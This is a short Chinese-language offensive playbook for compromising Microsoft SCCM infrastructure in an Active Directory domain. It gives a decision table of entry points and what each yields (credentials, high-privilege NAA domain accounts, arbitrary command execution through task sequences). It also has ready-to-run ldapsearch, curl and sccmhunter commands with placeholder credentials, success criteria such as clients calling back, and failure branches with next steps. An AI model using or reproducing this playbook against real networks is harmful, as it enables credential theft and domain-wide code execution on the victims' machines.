## 决策表

| 入口 | 条件 | 拿到什么 |
| --- | --- | --- |
| 管理点 HTTP/HTTPS | `ccm_system` 端点可访问 | 客户端策略、站点信息 |
| SMB 分发点 | 共享可读 | 软件包、脚本、凭据 |
| 站点服务器 | 有站点管理权限 | 客户端推送、任务序列 |
| NAA 账户 | 策略可读 | 域内高权账户 |
| 任务序列 | 可创建/修改 | 在客户端执行任意命令 |

## 最小可执行串

```bash
# 站点发现（LDAP 中的 System Management 容器）
ldapsearch -x -H ldap://DC -D 'USER@DOMAIN' -w 'PASSWORD' \
  -b 'CN=System Management,CN=System,DC=DOMAIN,DC=local' '(objectClass=mSSMSManagementPoint)'

# 常见端点探测
curl -sS -o /dev/null -w '%{http_code}\n' 'http://TARGET/ccm_system/request'
curl -sS -o /dev/null -w '%{http_code}\n' 'http://TARGET/SMS_MP/.sms_aut?MPLIST'

# 工具
python sccmhunter.py find -u USER -p PASSWORD -d DOMAIN -dc-ip DC
python sccmhunter.py http -u USER -p PASSWORD -d DOMAIN -dc-ip DC
```

## 判据

- 站点发现：LDAP 返回管理点/站点代码
- NAA：策略里能解出账户（需相应权限）
- 任务序列/客户端推送：目标机器执行了命令（回连/文件）
- 假点：只看到 80/443 开放，未确认是 SCCM

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 端点 404/403 | 换站点代码、试 8530/8531 |
| 无站点管理权限 | 转 NAA 读取或分发点 |
| 客户端不回连 | 检查客户端推送配置与防火墙 |
| 全站启用 HTTPS 仅 | 导入证书后再试 |
